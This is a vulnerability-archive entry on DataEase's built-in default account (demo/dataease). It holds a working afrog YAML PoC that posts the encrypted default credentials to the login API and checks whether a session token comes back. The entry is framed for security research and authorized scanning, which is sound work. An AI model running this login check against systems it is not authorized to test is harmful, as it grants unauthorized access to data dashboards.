---
title: 'dataease-default-account: Dataease Default Account'
cve: ''
severity: 高危
type: ''
vendor: dataease
product: Dataease Default Account
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dataease-default-account.yaml
biupoc_url: https://poc.biu.life/ti/tx-LGskFEEIT9OsUt58CGJiPguWoyESYzGMb0kBAVom3nCOo3NTNyyIpfGFlnd9DvEM_r6GRMO6Td6rl
references:
- https://github.com/dataease/dataease/blob/dev-v2/docs/README.en.md
- https://dataease.cn/docs/v1/faq/system_management/
- https://kb.fit2cloud.com/?p=b56de69d-9518-4a64-a63e-4c43e9a12b81
- https://bbs.fit2cloud.com/t/topic/3206
- https://docs.byteplus.com/en/docs/bytehouse/dataease
- https://dataease.io/docs/v1/dev_manual/dev_deployment/environment/
- https://iotdb.apache.org/UserGuide/latest/Ecosystem-Integration/DataEase.html
---

# dataease-default-account: Dataease Default Account

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tx-LGskFEEIT9OsUt58CGJiPguWoyESYzGMb0kBAVom3nCOo3NTNyyIpfGFlnd9DvEM_r6GRMO6Td6rl) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dataease Default Account
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dataease has a built-in account demo/dataease, and many developers forget to delete or change the account password.As a result, many Dataease can log in with this built-in account.When logging in, js encrypts the account password with the public key,so poc uses the account password encrypted by the public key,manually uses demo/dataease when logging in to the web page.DataEase有一个内置的demo/dataease，许多开发人员忘记删除或更改帐户密码。因此，许多DataEase可以使用这个内置帐户登录。在登录时，js使用公钥加密帐号密码，PoC使用公钥加密的帐号密码，在登录网页时就手动使用demo/dataase登录。

## PoC

```yaml
id: dataease-default-account

info:
  name: Dataease Default Account
  author: hbdxmz
  severity: high
  verified: true
  description: |-
    Dataease has a built-in account demo/dataease, and many developers forget to delete or change the account password. 
    As a result, many Dataease can log in with this built-in account. 
    When logging in, js encrypts the account password with the public key, 
    so poc uses the account password encrypted by the public key,  
    manually uses demo/dataease when logging in to the web page.
    DataEase有一个内置的demo/dataease，许多开发人员忘记删除或更改帐户密码。
    因此，许多DataEase可以使用这个内置帐户登录。
    在登录时，js使用公钥加密帐号密码，PoC使用公钥加密的帐号密码，在登录网页时就手动使用demo/dataase登录。
  reference:
    - https://github.com/dataease/dataease/issues/5995
  tags: dataease
  created: 2023/11/30

rules:
  r0:
    request:
      method: POST
      headers:
        Content-Type: application/json
      path: /api/auth/login
      body: |
        {
        "username": "HmFJtDmMa9MZjlWEpCNAo7Yh/hRBI7mrCRfFTok7wES7qcpIJ04x0OQXW5fwtL4WtN29408wyAupmtMjvvXjag==",
        "password": "sL+oQsnErJMYGiLyzXj/Hy2opaZcSnfjGtYtm48q8tdkkINxzTtAOFI2NgDoorchFE790vWQYIgo1CMyjJ2jnw==",
        "loginType": 0
        }
      follow_redirects: true
    expression: response.status == 200  && response.body.bcontains(b'"success":true,"message":null,"data":{"token":"ey')
expression: r0()
```

独立文件：[`pocs/2025/2025_dataease-default-account-dataease-default-account.yaml`](../../pocs/2025/2025_dataease-default-account-dataease-default-account.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dataease-default-account.yaml
- https://github.com/dataease/dataease/blob/dev-v2/docs/README.en.md
- https://dataease.cn/docs/v1/faq/system_management/
- https://kb.fit2cloud.com/?p=b56de69d-9518-4a64-a63e-4c43e9a12b81
- https://bbs.fit2cloud.com/t/topic/3206
- https://docs.byteplus.com/en/docs/bytehouse/dataease
- https://dataease.io/docs/v1/dev_manual/dev_deployment/environment/
- https://iotdb.apache.org/UserGuide/latest/Ecosystem-Integration/DataEase.html
